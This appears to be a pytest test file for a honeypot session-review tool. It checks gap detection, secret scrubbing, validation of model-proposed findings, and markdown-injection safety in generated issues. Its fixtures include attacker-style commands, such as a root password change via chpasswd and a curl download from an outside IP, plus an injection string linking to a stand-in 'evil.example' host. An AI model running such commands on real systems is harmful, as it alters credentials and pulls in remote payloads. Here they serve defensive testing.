"""python -m pytest apps/dagster/homelab (needs pytest, requests and bash)"""

from datetime import datetime, timezone

import review as r

AT = datetime(2026, 12, 20, 7, 0, tzinfo=timezone.utc)


def cmd(line, output="", exit_code="0", t=0):
    return {"type": "command", "t_ms": str(t), "line": line, "output": output, "exit_code": exit_code}


def group(*events, ips=("203.0.113.5",)):
    return {"visits": [{"session": f"0000000{n}-aaaa", "ip": ip, "at": AT, "group": None} for n, ip in enumerate(ips)],
            "session": "00000000-aaaa", "events": list(events), "ended": True}


def finding(**kw):
    return {"session": "S1", "command": 1, "real_server": "prints 1", "honeypot": "prints 2", "kind": "environment", "match": "new", "gap": None,
            "title": "Wrong number", "why": "V1 left", "change": "fix it", "test": "run it", "serious": "high", **kw}


def test_a_syntax_error_counts_only_if_bash_takes_the_script():
    error = "bash: line 1: syntax error near unexpected token `)'"
    assert [g["key"] for g in r.leads([cmd("x=$(case a in a) echo 1;; esac)", error, "2")], {})] == ["syntax )"]
    assert r.leads([cmd("echo )", error, "2")], {}) == []


def test_files_every_server_has():
    found = r.leads([cmd("cat /proc/self/stat", "cat: /proc/self/stat: No such file or directory", "1")], {})
    assert [g["key"] for g in found] == ["missing /proc/self/stat"]


def test_made_up_programs_are_not_missed():
    said = "bash: line 1: lockr: command not found\nbash: line 1: xxxxxx: command not found\nbash: line 2: ifconfig: command not found"
    assert [g["key"] for g in r.leads([cmd("lockr; xxxxxx; ifconfig", said, "127")], {})] == ["wanted ifconfig"]


def test_nothing_private_is_sent():
    events = [{"type": "auth_attempt", "t_ms": "0", "password": "hunter2-x", "success": "true"},
              cmd("echo root:S3cretPw|chpasswd; curl http://198.51.100.7/a; ping 203.0.113.5; cat /etc/hostname", "shop-server-9\nhunter2-x")]
    clean = r.Cleaner(("shop-server-9",))
    (text, part), = r.days([group(*events)], clean)
    for secret in ("hunter2-x", "S3cretPw", "198.51.100.7", "203.0.113.5", "shop-server-9", "00000000-aaaa"):
        assert secret not in text
    assert "V1" in text and "<ip1>" in text and len(part) == 1


def test_a_long_day_is_split_and_numbered_anew(monkeypatch):
    monkeypatch.setattr(r, "DAY", 3000)
    parts = r.days([group(cmd(f"echo {n} " + "x" * 1200)) for n in range(5)], r.Cleaner())
    assert len(parts) > 1 and sum(len(p) for _, p in parts) == 5
    assert all("session S1 " in text for text, _ in parts)


def test_only_findings_that_point_at_something_are_kept():
    g, clean = group(cmd("id", "uid=0")), r.Cleaner()
    r.days([g], clean)
    gaps = [{"id": 4, "status": "open"}, {"id": 5, "status": "not planned"}]
    answer = {"findings": [finding(), finding(session="S9"), finding(session="root"), finding(command=2), finding(command=0),
                           finding(match="expand", gap=4), finding(match="same", gap=77), finding(match="same", gap=5)]}
    kept, dropped = r.check(answer, [g], gaps, clean)
    assert [(k["match"], k["gap"]) for k in kept] == [("new", None), ("expand", 4)] and len(dropped) == 6
    assert kept[0]["why"] == "203.0.113.5 left"


def gap(**kw):
    return {"proven": True, "visits": 2, "addresses": 1, "first": AT, "last": AT, "kind": "environment", "serious": "high", "fact": "f", "why": "",
            "change": "", "test": "", "line": "id", "output": "", "session": "s", "command": 1, **kw}


def test_an_issue_cannot_be_broken_out_of_and_keeps_what_others_wrote():
    body = r.section(gap(line="x\n```\n@everyone http://evil.example/ ```"))
    assert body.count("```") == 4 and "http://" not in body
    assert r.plain("[click](http://evil.example) <img src=x> @someone #1", 200).count("http") == 0
    mine = "before\n" + body + "\nmy own notes"
    new = r.merged(mine, gap(visits=9))
    assert new.startswith("before\n") and new.endswith("\nmy own notes") and "9 visits" in new and new.count(r.START) == 1


def test_a_program_counts_as_unanswered_only_if_the_model_answered_it():
    events = [{"type": "unknown_command", "name": "sw_vers", "line": "sw_vers"},
              {"type": "unknown_command", "name": "lsblk", "line": "lsblk"},
              {"type": "generated", "line": "lsblk", "source": "llm"},
              cmd("sh -s", "", "0")]
    assert [g["key"] for g in r.leads(events, {})] == ["command lsblk"]


def test_a_pattern_that_matched_nothing_is_no_missing_file():
    said = "ls: cannot access '/home/*/.local/share/x': No such file or directory\nls: cannot access '/dev/ttyGSM*': No such file or directory"
    assert r.leads([cmd("ls -la /home/*/.local/share/x /dev/ttyGSM*", said, "2")], {}) == []


def test_one_search_for_many_things_is_one_gap():
    paths = ["/etc/smsd.conf", "/var/spool/sms/", "/usr/bin/qmuxd", "/dev/modem", "/var/log/smsd.log"]
    said = "\n".join(f"ls: cannot access '{p}': No such file or directory" for p in paths)
    found = r.leads([cmd("ls -la " + " ".join(paths), said, "2")], {})
    assert len(found) == 1 and found[0]["title"].startswith("Visitors look for 5 things at once")
    again = r.leads([cmd("ls -la " + " ".join(reversed(paths)), said, "2")], {})
    assert again[0]["key"] == found[0]["key"]
    two = r.leads([cmd("ls /etc/smsd.conf /dev/modem", "\n".join(said.split("\n")[0::3]), "2")], {})
    assert sorted(g["key"] for g in two) == ["wanted /dev/modem", "wanted /etc/smsd.conf"]
